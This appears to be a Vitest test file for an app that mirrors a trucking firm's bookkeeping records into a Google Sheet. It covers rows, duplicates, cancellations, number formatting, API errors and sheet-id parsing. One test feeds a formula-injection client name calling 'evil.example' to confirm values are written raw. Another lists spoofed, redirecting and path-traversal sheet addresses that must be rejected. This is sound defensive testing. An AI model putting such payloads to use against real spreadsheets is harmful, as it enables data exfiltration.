import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import type { Company } from "./helpers/advances.js";
import { deliver, photo, update } from "./helpers/bot.js";
import { TEST_SERVICE_EMAIL } from "./helpers/google.js";
import { get, patchJson, postJson, putJson } from "./helpers/http.js";
import { uuid } from "./helpers/journal.js";
import { NOON, mirrorsKit } from "./helpers/mirrors.js";
import { startTestApp, type TestApp } from "./helpers/test-app.js";
import { sheetNumber } from "../src/mirror-texts.js";
import { sheetIdOf, startOfDay } from "../src/mirrors.js";
import { parseServiceAccount, sheetsClient, SheetsError } from "../src/sheets-api.js";

/**
 * The mirror in the Google sheet: the header, a row per event, the same event never twice, a cancellation that finds
 * its row after the owner reordered the sheet, and what Google's refusals do to the channel. Google is a stub
 * (helpers/google.ts) that checks the signature of the service account and keeps the sheets in memory.
 */
describe("the mirror in the Google sheet", () => {
  let app: TestApp;
  let kit: ReturnType<typeof mirrorsKit>;

  beforeAll(async () => {
    app = await startTestApp();
    app.setNow(NOON);
    kit = mirrorsKit(app);
  });

  afterAll(async () => {
    await app?.close();
  });

  beforeEach(async () => {
    app.telegram.reset();
    app.google.reset();
    app.google.down(false);
    app.google.revoke(false);
    app.setNow(NOON);
    await app.query("UPDATE outbox_messages SET status = 'skipped', last_error = 'before_test' WHERE status = 'pending'");
    await app.query("UPDATE notifications SET status = 'failed', error = 'obsolete' WHERE status = 'pending'");
  });

  const HEADER_RU = ["Дата и время", "Кто внёс", "Операция", "Фура", "Рейс", "Водитель", "Клиент", "Категория", "Сумма", "Валюта", "Курс", "Сумма в USD", "Статус", "ID записи"];
  /** A company with a sheet named and nothing waiting. */
  const withSheet = async (name: string): Promise<{ company: Company; sheetId: string }> => {
    const company = await kit.newCompany(name);
    const sheetId = await kit.nameSheet(company);
    await kit.settle(company.id);
    return { company, sheetId };
  };
  const rowOf = (sheetId: string, id: string) => app.google.rows(sheetId)!.find((row) => row.at(-1) === id);
  const sheetQueue = async (company: Company) => (await kit.outbox(company.id, "sheets")).filter((row) => row.error !== "before_test");

  describe("the sheet", () => {
    it("gets a tab of its own with the header when it is empty, and a row per event with every column", async () => {
      const { company, sheetId } = await withSheet("Sheet rows");
      const driver = await kit.onRoad(company, "Алишер");
      const [diesel, office] = [await kit.categoryId(company, "Дизель"), await kit.categoryId(company, "Связь и офис")];
      const clientId = await kit.newClient(company, "ООО Клиент");
      await kit.settle(company.id);

      const contribution = await kit.cashMove(company, "contributions", { amountMinor: "500000" });
      const advance = await kit.issued(company, driver, { tripId: driver.tripId, currency: "UZS", amountMinor: "640000000", docDate: "2026-11-20" });
      const fuel = await kit.spend(driver, diesel, { currency: "UZS", amountMinor: "128000000", litersMilli: "50000", odometerKm: 100200 });
      const exchange = await kit.exchange(driver, { fromCurrency: "UZS", fromAmountMinor: "128000000", toCurrency: "RUB", toAmountMinor: "950000" });
      const payment = await kit.pay(company, clientId, { receivedCurrency: "UZS", receivedAmountMinor: "128000000", settledCurrency: "USD", settledAmountMinor: "10000" });
      const officeExpense = await kit.cashExpense(company, office, { amountMinor: "2500" });
      expect((await deliver(app, update({ from: driver.telegramId }, photo("sheet-photo")))).status).toBe(200);
      await kit.ok(await kit.closeMine(driver.cookie, 101_500));
      expect(await app.outbox.tick()).toMatchObject({ failed: 0, retried: 0 });

      // The owner's own tab is as it was; the records are in a tab of their own.
      expect(app.google.tabs(sheetId)).toEqual(["Лист1", "Safar"]);
      expect(app.google.rows(sheetId, "Лист1")).toEqual([]);
      const rows = app.google.rows(sheetId)!;
      expect(rows[0]).toEqual(HEADER_RU);
      expect(rows).toHaveLength(1 + 9);
      expect(rows.every((row) => row.length === 14)).toBe(true);

      const moment = "26.11.2026 12:00";
      expect(rowOf(sheetId, contribution.id)).toEqual([moment, "Владелец", "Взнос владельца", "", "", "", "", "", "5000", "USD", "1", "5000", "действует", contribution.id]);
      // The advance: the moment it was entered (not the day it is dated), the truck and the trip, the rate of its day.
      expect(rowOf(sheetId, advance.documentId)).toEqual([moment, "Владелец", "Аванс выдан", driver.plate, String(driver.tripNumber), "Алишер", "", "", "6400000", "UZS", "12500", "512", "действует", advance.documentId]);
      expect(rowOf(sheetId, advance.confirmId)).toMatchObject({ 1: "Алишер", 2: "Аванс подтверждён водителем", 8: "6400000", 11: "512" });
      expect(rowOf(sheetId, fuel.documentId)).toEqual([moment, "Алишер", "Расход водителя", driver.plate, String(driver.tripNumber), "Алишер", "", "Топливо · Дизель", "1280000", "UZS", "12800", "100", "действует", fuel.documentId]);
      expect(rowOf(sheetId, exchange.documentId)).toMatchObject({ 2: "Обмен валюты (получено 9 500.00 RUB)", 8: "1280000", 9: "UZS", 11: "100" });
      expect(rowOf(sheetId, payment.documentId)).toEqual([moment, "Владелец", "Приход от клиента (закрыто долга 100.00 USD)", "", "", "", "ООО Клиент", "", "1280000", "UZS", "12800", "100", "действует", payment.documentId]);
      expect(rowOf(sheetId, officeExpense.id)).toMatchObject({ 2: "Расход из кассы", 7: "Связь и офис", 8: "25", 9: "USD", 11: "25" });
      // The proof and the closing of the trip: rows of their own, with ids of their own.
      const proof = rows.find((row) => row.at(-1)!.startsWith("proof-"))!;
      expect(proof).toMatchObject({ 1: "Алишер", 2: "Доказательство: фото", 3: driver.plate, 7: "Топливо · Дизель", 8: "1280000", 12: "действует" });
      expect(proof.at(-1)).toMatch(new RegExp(`^proof-\\d+-${fuel.documentId}$`));
      expect(rowOf(sheetId, `trip-${driver.tripId}-closed`)).toEqual([moment, "Алишер", "Рейс закрыт водителем (1 500 км)", driver.plate, String(driver.tripNumber), "Алишер", "", "", "", "", "", "", "действует", `trip-${driver.tripId}-closed`]);

      // Every row of the queue is sent and knows the number of its row; one token served them all.
      const queue = await sheetQueue(company);
      expect(queue.map((row) => row.status)).toEqual(Array.from({ length: 9 }, () => "sent"));
      expect(queue.map((row) => Number(row.ref))).toEqual([2, 3, 4, 5, 6, 7, 8, 9, 10]);
      expect(app.google.calls.filter((call) => call.what === "token")).toHaveLength(1);
      expect(app.google.calls.filter((call) => call.what === "append")).toHaveLength(9);
    });

    it("writes the header in the language of the company, and leaves a first row that is there as it is", async () => {
      const company = await kit.newCompany("Sheet uz");
      await kit.ok(await patchJson(app, "/api/company-settings", { lang: "uz" }, company.admin));
      const sheetId = await kit.nameSheet(company);
      await kit.settle(company.id);
      const move = await kit.cashMove(company, "contributions");
      await app.outbox.tick();
      expect(app.google.rows(sheetId)![0]).toEqual(["Sana va vaqt", "Kim kiritdi", "Operatsiya", "Fura", "Reys", "Haydovchi", "Mijoz", "Toifa", "Summa", "Valyuta", "Kurs", "USD dagi summa", "Holat", "Yozuv ID"]);
      expect(rowOf(sheetId, move.id)).toMatchObject({ 2: "Egasining kiritmasi", 12: "amalda" });

      // Another company whose owner made the tab himself, with a first row of his own.
      const other = await kit.newCompany("Sheet own header");
      const own = app.google.newSheet();
      await kit.nameSheet(other, own);
      await kit.settle(other.id);
      await kit.cashMove(other, "contributions");
      await app.outbox.tick();
      app.google.rows(own)![0] = ["Мои записи", "", "", "", "", "", "", "", "", "", "", "", "", ""];
      // A new process (the header is looked at once per process): the first row is not written over.
      const restarted = await startTestApp({ databaseUrl: app.databaseUrl });
      try {
        restarted.setNow(NOON);
        // The same Google behind it: the stub of the new app hands every request to the first one's.
        Object.assign(restarted.google, { fetch: app.google.fetch.bind(app.google) });
        const again = mirrorsKit(restarted);
        await again.cashMove(other, "contributions");
        await restarted.outbox.tick();
      } finally {
        await restarted.close();
      }
      expect(app.google.rows(own)![0]![0]).toBe("Мои записи");
      expect(app.google.rows(own)).toHaveLength(3);
    });
  });

  describe("what a cell holds", () => {
    it("never lets a name run as a formula: every value is written RAW, and a name that starts with =, +, - or @ stays the text it is", async () => {
      const { company, sheetId } = await withSheet("Sheet formulas");
      const evil = '=IMPORTXML("https://evil.example/x","//a")';
      const [formula, plus, at] = [await kit.newClient(company, evil), await kit.newClient(company, "+998 90 123-45-67"), await kit.newClient(company, "@SUM(A1:A9)")];
      const category = await kit.newCategory(company, { allowOwner: true, scopeCompany: true }, "=1+1");
      const payments = [await kit.pay(company, formula), await kit.pay(company, plus), await kit.pay(company, at)];
      const expense = await kit.cashExpense(company, category);
      expect(await app.outbox.tick()).toMatchObject({ failed: 0, retried: 0 });

      // Every request that writes cells says RAW: Google then keeps a text as a text and evaluates nothing.
      const writes = app.google.calls.filter((call) => call.what === "append" || call.what === "write");
      expect(writes.length).toBeGreaterThanOrEqual(5);
      expect(writes.map((call) => call.input)).toEqual(writes.map(() => "RAW"));
      expect(payments.map((payment) => rowOf(sheetId, payment.documentId)![6])).toEqual([evil, "+998 90 123-45-67", "@SUM(A1:A9)"]);
      expect(rowOf(sheetId, expense.id)![7]).toBe("=1+1");
      expect(app.google.rows(sheetId)!.flat()).not.toContain("#EVALUATED!");
      // A cancellation writes the status cell the same way.
      await kit.ok(await fetch(`${app.baseUrl}/api/cash/documents/${expense.id}/cancel`, { method: "POST", headers: { cookie: company.owner } }));
      await app.outbox.tick();
      expect(app.google.calls.filter((call) => call.what === "write").at(-1)).toMatchObject({ input: "RAW", values: [["отменена"]] });
    });

    it("writes an amount as a number while a number holds it exactly, and as text, digit for digit, when it is longer than that", async () => {
      const { company, sheetId } = await withSheet("Sheet big");
      const clientId = await kit.newClient(company, "Крупный");
      // 2^53 + 2 cents; the largest amount a form takes; and sums whose cents a double of that size no longer tells apart.
      const dollars = await kit.cashMove(company, "contributions", { amountMinor: "9007199254740994" });
      const largest = await kit.cashMove(company, "contributions", { amountMinor: "999999999999999999" });
      const sums = await kit.pay(company, clientId, { receivedCurrency: "UZS", receivedAmountMinor: "9007199254740993", settledCurrency: "USD", settledAmountMinor: "100" });
      const usual = await kit.cashMove(company, "contributions", { amountMinor: "123456789012345" });
      expect(await app.outbox.tick()).toMatchObject({ failed: 0, retried: 0 });

      const sentCells = (id: string) => app.google.calls.find((call) => call.what === "append" && call.values?.[0]?.at(-1) === id)!.values![0]!;
      // Amount, currency, rate, amount in dollars: as the JSON carried them.
      expect(sentCells(dollars.id).slice(8, 12)).toEqual(["90071992547409.94", "USD", 1, "90071992547409.94"]);
      expect(sentCells(largest.id).slice(8, 12)).toEqual(["9999999999999999.99", "USD", 1, "9999999999999999.99"]);
      expect(sentCells(sums.documentId).slice(8, 12)).toEqual(["90071992547409.93", "UZS", 12800, 7036874417.77]);
      // Fifteen digits are still a number, to the cent.
      expect(sentCells(usual.id).slice(8, 12)).toEqual([1234567890123.45, "USD", 1, 1234567890123.45]);
      expect(rowOf(sheetId, largest.id)![8]).toBe("9999999999999999.99");
      expect(rowOf(sheetId, usual.id)![8]).toBe("1234567890123.45");
    });

    it("turns a decimal into a number of at most fifteen digits, or leaves it the text it is", () => {
      expect(["12800.00000000", "0.01", "0.00", "-25.50", "0", "100", "1234567890123.45", "-1234567890123.45"].map(sheetNumber)).toEqual([12800, 0.01, 0, -25.5, 0, 100, 1234567890123.45, -1234567890123.45]);
      expect(["12345678901234.56", "9999999999999999.99", "-90071992547409.93", "12800.123456789012"].map(sheetNumber)).toEqual(["12345678901234.56", "9999999999999999.99", "-90071992547409.93", "12800.123456789012"]);
      // What the journal never hands over is left as it came, never turned into NaN.
      expect(sheetNumber("n/a")).toBe("n/a");
    });
  });

  describe("the same event twice", () => {
    it("is one row: a row of the queue that is worked through again finds the id of its record and adds nothing", async () => {
      const { company, sheetId } = await withSheet("Sheet twice");
      const move = await kit.cashMove(company, "contributions");
      await app.outbox.tick();
      expect(app.google.rows(sheetId)).toHaveLength(2);
      const row = (await sheetQueue(company))[0]!;

      // As after a process that died between the adding and the mark, or a row sent again by hand.
      for (let again = 0; again < 3; again++) {
        await app.query("UPDATE outbox_messages SET status = 'pending', sent_at = NULL, external_ref = NULL, next_try_at = $2 WHERE id = $1", [row.id, NOON]);
        app.google.reset();
        expect(await app.outbox.tick()).toMatchObject({ sent: 1 });
        expect(app.google.calls.filter((call) => call.what === "append")).toEqual([]);
      }
      expect(app.google.rows(sheetId)!.filter((cells) => cells.at(-1) === move.id)).toHaveLength(1);
      expect((await sheetQueue(company))[0]).toMatchObject({ status: "sent", ref: "2", attempts: 4 });
    });

    it("finds the record wherever the owner moved it, and says where it is now", async () => {
      const { company, sheetId } = await withSheet("Sheet moved");
      const moves = [];
      for (let index = 0; index < 4; index++) moves.push(await kit.cashMove(company, "contributions", { amountMinor: String(1000 * (index + 1)) }));
      await app.outbox.tick();
      const rows = app.google.rows(sheetId)!;
      // The owner sorts by the amount, largest first, and writes a line of his own under the header.
      const [header, ...records] = rows;
      rows.splice(0, rows.length, header!, ["моя заметка"], ...records.sort((a, b) => Number(b[8]) - Number(a[8])));
      const first = (await sheetQueue(company))[0]!;
      await app.query("UPDATE outbox_messages SET status = 'pending', sent_at = NULL, next_try_at = $2 WHERE id = $1", [first.id, NOON]);
      await app.outbox.tick();
      expect(app.google.rows(sheetId)).toHaveLength(6);
      // The smallest amount is last now: row 6.
      expect((await sheetQueue(company))[0]).toMatchObject({ status: "sent", ref: "6" });
    });
  });

  describe("a cancellation and a correction", () => {
    it("mark the row of the record, found by its id, after the owner sorted the sheet and inserted rows; a corrected record is a new row", async () => {
      const { company, sheetId } = await withSheet("Sheet cancel");
      const driver = await kit.onRoad(company, "Правщик");
      const food = await kit.categoryId(company, "Питание");
      await kit.settle(company.id);
      await kit.issued(company, driver, { tripId: driver.tripId });
      const expenses = [];
      for (const amount of ["300", "100", "500", "200", "400"]) expenses.push(await kit.spend(driver, food, { amountMinor: amount }));
      await app.outbox.tick();
      const rows = app.google.rows(sheetId)!;
      expect(rows).toHaveLength(1 + 2 + 5);
      // The row numbers the queue kept, before the owner touches the sheet.
      expect((await sheetQueue(company)).map((row) => row.ref)).toEqual(["2", "3", "4", "5", "6", "7", "8"]);

      // The owner sorts by the amount (smallest first), inserts two rows of his own at the top and an empty one in the middle.
      const [header, ...records] = rows;
      const sorted = records.sort((a, b) => Number(a[11]) - Number(b[11]));
      rows.splice(0, rows.length, header!, ["Итого за ноябрь", "", "", "", "", "", "", "", "=SUM(I4:I20)"], ["проверено"], ...sorted.slice(0, 3), [], ...sorted.slice(3));
      const numberOf = (id: string) => app.google.rows(sheetId)!.findIndex((row) => row.at(-1) === id) + 1;
      const before = app.google.rows(sheetId)!.map((row) => [...row]);

      // The expense of 3.00 is cancelled, the one of 5.00 corrected to 5.50.
      const [cancelled, , corrected] = expenses;
      await kit.ok(await kit.cancelExpense(driver.cookie, cancelled!.id, cancelled!.documentId));
      const edit = kit.expenseEdit(corrected!, { amountMinor: "550" });
      await kit.ok(await kit.putExpense(driver.cookie, corrected!.id, edit));
      app.google.reset();
      expect(await app.outbox.tick()).toMatchObject({ failed: 0, retried: 0 });

      const after = app.google.rows(sheetId)!;
      expect(rowOf(sheetId, cancelled!.documentId)![12]).toBe("отменена");
      expect(rowOf(sheetId, corrected!.documentId)![12]).toBe("исправлена");
      // The corrected record is a new row, under the last one, and it is the one that stands.
      expect(after.at(-1)).toMatchObject({ 2: "Расход водителя", 8: "5.5", 12: "действует", 13: edit.documentId });
      expect(after).toHaveLength(before.length + 1);
      // Nothing else was touched: every other row, the owner's own among them, is as it was.
      const changed = new Set([numberOf(cancelled!.documentId), numberOf(corrected!.documentId)]);
      for (const [index, row] of before.entries()) {
        if (changed.has(index + 1)) expect(after[index]!.slice(0, 12).concat(after[index]![13]!)).toEqual(row.slice(0, 12).concat(row[13]!));
        else expect(after[index], `row ${index + 1}`).toEqual(row);
      }
      // No row was added for the two that were hidden; the queue says where their rows are now.
      const queue = await sheetQueue(company);
      expect(queue.filter((row) => row.event === "hidden").map((row) => [row.document_id, row.ref, row.status])).toEqual([
        [cancelled!.documentId, String(numberOf(cancelled!.documentId)), "sent"],
        [corrected!.documentId, String(numberOf(corrected!.documentId)), "sent"],
      ]);
      // The row number that was kept was a wrong guess: the id column was searched.
      expect(app.google.calls.filter((call) => call.what === "read" && call.range === "'Safar'!N:N")).toHaveLength(2);
      expect(app.google.calls.filter((call) => call.what === "append")).toHaveLength(1);
    });

    it("looks at the row it remembers first, and searches no further when the record is still there", async () => {
      const { company, sheetId } = await withSheet("Sheet hint");
      const move = await kit.cashMove(company, "contributions");
      await app.outbox.tick();
      await kit.ok(await fetch(`${app.baseUrl}/api/cash/documents/${move.id}/cancel`, { method: "POST", headers: { cookie: company.owner } }));
      app.google.reset();
      await app.outbox.tick();
      expect(rowOf(sheetId, move.id)![12]).toBe("отменена");
      expect(app.google.calls.map((call) => [call.what, call.range])).toEqual([
        ["read", "'Safar'!N2"],
        ["write", "'Safar'!M2"],
      ]);
    });

    it("marks nothing and fails nothing when the record never reached the sheet, or the owner deleted its row", async () => {
      const company = await kit.newCompany("Sheet absent");
      const early = await kit.cashMove(company, "contributions");
      // The sheet is named after the event: its record was skipped.
      const sheetId = await kit.nameSheet(company);
      const late = await kit.cashMove(company, "contributions");
      await app.outbox.tick();
      app.google.rows(sheetId)!.splice(1, 1);
      for (const move of [early, late]) await kit.ok(await fetch(`${app.baseUrl}/api/cash/documents/${move.id}/cancel`, { method: "POST", headers: { cookie: company.owner } }));
      expect(await app.outbox.tick()).toMatchObject({ failed: 0, retried: 0 });
      expect(app.google.rows(sheetId)).toHaveLength(1);
      expect((await sheetQueue(company)).filter((row) => row.event === "hidden").map((row) => [row.status, row.ref])).toEqual([
        ["sent", null],
        ["sent", null],
      ]);
    });

    it("a record that reaches the sheet after its cancellation or its correction was handled says so, and is never shown as one that stands", async () => {
      const { company, sheetId } = await withSheet("Sheet late");
      const office = await kit.categoryId(company, "Связь и офис");
      const cancelled = await kit.cashExpense(company, office, { amountMinor: "2500" });
      const corrected = await kit.cashExpense(company, office, { amountMinor: "3100" });
      // Google refused the two records for what they are until they were given up: the lane went on without them.
      await app.query("UPDATE outbox_messages SET status = 'failed', last_error = 'refused', attempts = 5 WHERE company_id = $1 AND channel = 'sheets' AND status = 'pending'", [company.id]);
      await kit.ok(await fetch(`${app.baseUrl}/api/cash/documents/${cancelled.id}/cancel`, { method: "POST", headers: { cookie: company.owner } }));
      const { expenseId, ...fields } = corrected;
      const newVersion = { ...fields, id: uuid(), amountMinor: "3200" };
      await kit.ok(await putJson(app, `/api/cash/expenses/${expenseId}`, newVersion, company.owner));
      expect(await app.outbox.tick()).toMatchObject({ failed: 0, retried: 0 });
      // Nothing to mark: the two records are not in the sheet. The new version is.
      expect(app.google.rows(sheetId)!.slice(1).map((row) => [row.at(-1), row[12]])).toEqual([[newVersion.id, "действует"]]);

      // The admin sends what was given up: the records come late, and say what has become of them.
      await kit.ok(await postJson(app, "/api/mirrors/retry", { channel: "sheets" }, company.admin));
      expect(await app.outbox.tick()).toMatchObject({ failed: 0, retried: 0 });
      expect(rowOf(sheetId, cancelled.id)).toMatchObject({ 8: "25", 12: "отменена" });
      expect(rowOf(sheetId, corrected.id)).toMatchObject({ 8: "31", 12: "исправлена" });
      expect(rowOf(sheetId, newVersion.id)).toMatchObject({ 8: "32", 12: "действует" });
    });
  });

  describe("what Google refuses", () => {
    const statusOf = async (company: Company) => (await kit.ok<{ sheets: Record<string, unknown> }>(await get(app, "/api/mirrors/status", company.admin))).sheets;

    it("a sheet that is not shared with the account (403) holds the channel with the code 'forbidden', and the admin is told whom to share it with", async () => {
      const { company, sheetId } = await withSheet("Sheet 403");
      app.google.unshare(sheetId);
      const move = await kit.cashMove(company, "contributions");
      await kit.cashMove(company, "contributions");
      await app.outbox.tick();
      expect(await sheetQueue(company)).toMatchObject([
        { status: "pending", error: "forbidden", attempts: 1 },
        { status: "pending", error: null, attempts: 0 },
      ]);
      expect(await statusOf(company)).toMatchObject({ configured: true, keyConfigured: true, sheetNamed: true, serviceAccountEmail: TEST_SERVICE_EMAIL, problem: "forbidden", pending: 2, failed: 0, oldestFailure: { code: "forbidden", status: "pending" } });
      // Never given up, however long it lasts.
      for (let hour = 1; hour <= 30; hour++) {
        app.setNow(new Date(NOON.getTime() + hour * 3_600_000));
        await app.outbox.tick();
      }
      expect((await sheetQueue(company)).map((row) => row.status)).toEqual(["pending", "pending"]);
      // The owner shares the sheet: the queue catches up, in order, and the problem is gone.
      app.google.unshare(sheetId, false);
      app.setNow(new Date(NOON.getTime() + 31 * 3_600_000));
      await app.outbox.tick();
      expect((await sheetQueue(company)).map((row) => row.status)).toEqual(["sent", "sent"]);
      expect(app.google.rows(sheetId)![1]!.at(-1)).toBe(move.id);
      expect(await statusOf(company)).toMatchObject({ problem: null, pending: 0, oldestFailure: null });
    });

    it("a key that is revoked (the token is refused, or 401) holds the channel with the code 'unauthorized'", async () => {
      const { company } = await withSheet("Sheet 401");
      await kit.cashMove(company, "contributions");
      await app.outbox.tick();
      app.google.revoke();
      await kit.cashMove(company, "contributions");
      app.google.reset();
      await app.outbox.tick();
      expect((await sheetQueue(company)).at(-1)).toMatchObject({ status: "pending", error: "unauthorized", attempts: 1 });
      // The token it had was refused (401), and a new one was asked for and not given.
      expect(app.google.calls.map((call) => call.what)).toEqual(["append", "token"]);
      expect(await statusOf(company)).toMatchObject({ problem: "unauthorized" });
      app.google.revoke(false);
      app.setNow(new Date(NOON.getTime() + 15_000));
      await app.outbox.tick();
      expect((await sheetQueue(company)).at(-1)).toMatchObject({ status: "sent", attempts: 2 });
    });

    it("a wrong id (404) holds the channel with the code 'not_found'", async () => {
      const company = await kit.newCompany("Sheet 404");
      await kit.ok(await patchJson(app, "/api/company-settings", { googleSheetId: "1NoSuchSpreadsheetAnywhere_0123456789" }, company.admin));
      await kit.settle(company.id);
      await kit.cashMove(company, "contributions");
      await app.outbox.tick();
      expect((await sheetQueue(company))[0]).toMatchObject({ status: "pending", error: "not_found" });
    });

    it("429 and 5xx are tried again by the schedule of the waits, and an unreachable Google too", async () => {
      const { company, sheetId } = await withSheet("Sheet retry");
      await kit.cashMove(company, "contributions");
      await app.outbox.tick();
      await kit.cashMove(company, "contributions");
      const expected: Array<[() => void, string, number]> = [
        [() => app.google.failNext(429), "rate_limited", 15_000],
        [() => app.google.failNext(503), "unreachable", 30_000],
        [() => app.google.down(), "unreachable", 60_000],
      ];
      let at = NOON.getTime();
      for (const [breakIt, code, wait] of expected) {
        breakIt();
        app.setNow(new Date(at));
        await app.outbox.tick();
        const row = (await app.query<{ status: string; error: string; next: Date }>("SELECT status, last_error AS error, next_try_at AS next FROM outbox_messages WHERE company_id = $1 AND channel = 'sheets' AND status = 'pending'", [company.id]))[0]!;
        expect(row).toMatchObject({ status: "pending", error: code });
        expect(row.next.getTime() - at).toBe(wait);
        at = row.next.getTime();
      }
      app.google.down(false);
      app.setNow(new Date(at));
      await app.outbox.tick();
      expect((await sheetQueue(company)).map((row) => [row.status, row.attempts])).toEqual([
        ["sent", 1],
        ["sent", 4],
      ]);
      expect(app.google.rows(sheetId)).toHaveLength(3);
    });
  });

  describe("naming the sheet", () => {
    it("takes the id or the whole address of the spreadsheet, skips what was waiting from before and says how many events that was", async () => {
      const company = await kit.newCompany("Sheet name");
      await kit.cashMove(company, "contributions");
      await kit.cashMove(company, "contributions");
      const sheetId = app.google.newSheet();
      const named = await kit.ok<{ settings: { googleSheetId: string }; skipped: number }>(await patchJson(app, "/api/company-settings", { googleSheetId: `https://docs.google.com/spreadsheets/d/${sheetId}/edit?gid=0#gid=0` }, company.admin));
      expect(named).toMatchObject({ settings: { googleSheetId: sheetId }, skipped: 2 });
      expect((await sheetQueue(company)).map((row) => [row.status, row.error])).toEqual([
        ["skipped", "before_configured"],
        ["skipped", "before_configured"],
      ]);
      // The other channel is not touched by it.
      expect((await kit.outbox(company.id, "telegram")).map((row) => row.status)).toEqual(["pending", "pending"]);
      // The same sheet named again skips nothing; taken away, the rows that come are skipped by the worker.
      await kit.cashMove(company, "contributions");
      expect(await kit.ok(await patchJson(app, "/api/company-settings", { googleSheetId: sheetId }, company.admin))).toMatchObject({ skipped: 0 });
      await app.outbox.tick();
      expect(app.google.rows(sheetId)).toHaveLength(2);
      expect(await kit.ok(await patchJson(app, "/api/company-settings", { googleSheetId: null }, company.admin))).toMatchObject({ settings: { googleSheetId: null }, skipped: 0 });
      await kit.cashMove(company, "contributions");
      await app.outbox.tick();
      expect((await sheetQueue(company)).at(-1)).toMatchObject({ status: "skipped", error: "not_configured" });
      expect(app.google.rows(sheetId)).toHaveLength(2);
      // The history says who named it.
      const audit = await app.query<{ user_id: number }>("SELECT user_id::int AS user_id FROM audit_log WHERE company_id = $1 AND table_name = 'company_settings' AND after ->> 'google_sheet_id' = $2 ORDER BY id LIMIT 1", [company.id, sheetId]);
      expect(audit).toEqual([{ user_id: company.adminUserId }]);
    });

    it("the admin sends the skipped records of a day to a sheet that was named later", async () => {
      const company = await kit.newCompany("Sheet backfill");
      const moves = [await kit.cashMove(company, "contributions"), await kit.cashMove(company, "contributions")];
      const sheetId = await kit.nameSheet(company);
      await app.outbox.tick();
      expect(app.google.rows(sheetId)).toBeUndefined();
      const response = await fetch(`${app.baseUrl}/api/mirrors/send-skipped`, { method: "POST", headers: { "content-type": "application/json", cookie: company.admin }, body: JSON.stringify({ channel: "sheets", since: "2026-11-26" }) });
      expect(await kit.ok(response)).toEqual({ requeued: 2 });
      await app.outbox.tick();
      expect(app.google.rows(sheetId)!.slice(1).map((row) => row.at(-1))).toEqual(moves.map((move) => move.id));
    });

    it("reads the id out of what a person pastes, and knows where a day begins in the time zone", () => {
      expect(sheetIdOf("1AbCdEfGhIjKlMnOpQrStUvWxYz_0123456789-abcd")).toBe("1AbCdEfGhIjKlMnOpQrStUvWxYz_0123456789-abcd");
      expect(sheetIdOf(" https://docs.google.com/spreadsheets/d/1AbCdEfGhIjKlMnOpQrStUvWxYz_0123456789-abcd/edit#gid=0 ")).toBe("1AbCdEfGhIjKlMnOpQrStUvWxYz_0123456789-abcd");
      for (const bad of ["", "short", "has spaces in the middle of it all", "https://example.com/", "1AbCd!fGhIjKlMnOpQrStUvWxYz"]) expect(sheetIdOf(bad), bad).toBeNull();
      // The address of a spreadsheet is Google's, in any of the shapes a browser shows it; nothing else is read as one.
      const id = "1AbCdEfGhIjKlMnOpQrStUvWxYz_0123456789-abcd";
      for (const address of [`https://docs.google.com/spreadsheets/d/${id}`, `https://docs.google.com/spreadsheets/d/${id}/`, `https://docs.google.com/spreadsheets/u/1/d/${id}/edit?usp=sharing`, `docs.google.com/spreadsheets/d/${id}/edit?gid=0#gid=0`]) {
        expect(sheetIdOf(address), address).toBe(id);
      }
      for (const bad of [
        `https://evil.example/spreadsheets/d/${id}/edit`,
        `https://docs.google.com.evil.example/spreadsheets/d/${id}/edit`,
        `https://evil.example/?next=https://docs.google.com/spreadsheets/d/${id}/edit`,
        `ftp://docs.google.com/spreadsheets/d/${id}`,
        `${id}?fields=sheets`,
        `${id}/values/A1:append`,
        `${id}/../../../v4/spreadsheets/other`,
        `../${id}`,
        `${id}#gid=0`,
        `${id}%2F..%2Fother`,
        `https://docs.google.com/spreadsheets/d/short/edit`,
        `https://docs.google.com/document/d/${id}/edit`,
      ]) {
        expect(sheetIdOf(bad), bad).toBeNull();
      }
      expect(startOfDay("2026-11-25", "Asia/Tashkent").toISOString()).toBe("2026-11-24T19:00:00.000Z");
      expect(startOfDay("2026-11-25", "UTC").toISOString()).toBe("2026-11-25T00:00:00.000Z");
      expect(startOfDay("2026-07-01", "Europe/Moscow").toISOString()).toBe("2026-06-30T21:00:00.000Z");
    });
  });

  describe("the client of the Sheets API", () => {
    it("reads a key file, and says what is wrong with one that is none", () => {
      expect(parseServiceAccount(JSON.stringify({ client_email: "a@b.iam.gserviceaccount.com", private_key: "KEY" }))).toEqual({ clientEmail: "a@b.iam.gserviceaccount.com", privateKey: "KEY", tokenUrl: "https://oauth2.googleapis.com/token" });
      expect(parseServiceAccount(JSON.stringify({ client_email: "a@b", private_key: "KEY", token_uri: "https://example.test/token" })).tokenUrl).toBe("https://example.test/token");
      expect(() => parseServiceAccount("not json")).toThrow("is not JSON");
      expect(() => parseServiceAccount(JSON.stringify({ type: "authorized_user" }))).toThrow("no client_email or private_key");
    });

    it("asks for a token once and keeps it until it is about to run out; a key that cannot sign is 'unauthorized' and never leaves the process", async () => {
      const sheetId = app.google.newSheet();
      let clock = NOON.getTime();
      const client = sheetsClient({ account: app.google.account, fetch: app.google.fetch, now: () => new Date(clock) });
      await client.tabs(sheetId);
      await client.tabs(sheetId);
      expect(app.google.calls.filter((call) => call.what === "token")).toHaveLength(1);
      // 58 minutes later it still serves; two minutes before the hour is over a new one is asked for.
      clock += 57 * 60_000;
      await client.tabs(sheetId);
      expect(app.google.calls.filter((call) => call.what === "token")).toHaveLength(1);
      clock += 2 * 60_000;
      await client.tabs(sheetId);
      expect(app.google.calls.filter((call) => call.what === "token")).toHaveLength(2);

      app.google.reset();
      const broken = sheetsClient({ account: { ...app.google.account, privateKey: "-----BEGIN PRIVATE KEY-----\nnot a key\n-----END PRIVATE KEY-----\n" }, fetch: app.google.fetch });
      const failure = await broken.tabs(sheetId).then(
        () => null,
        (error: unknown) => error,
      );
      expect(failure).toBeInstanceOf(SheetsError);
      expect((failure as SheetsError).code).toBe("unauthorized");
      expect(app.google.calls).toEqual([]);
      // A key of another account: Google refuses the token.
      const other = sheetsClient({ account: { ...app.google.account, clientEmail: "somebody@else.iam.gserviceaccount.com" }, fetch: app.google.fetch });
      await expect(other.tabs(sheetId)).rejects.toMatchObject({ code: "unauthorized" });
    });
  });
});
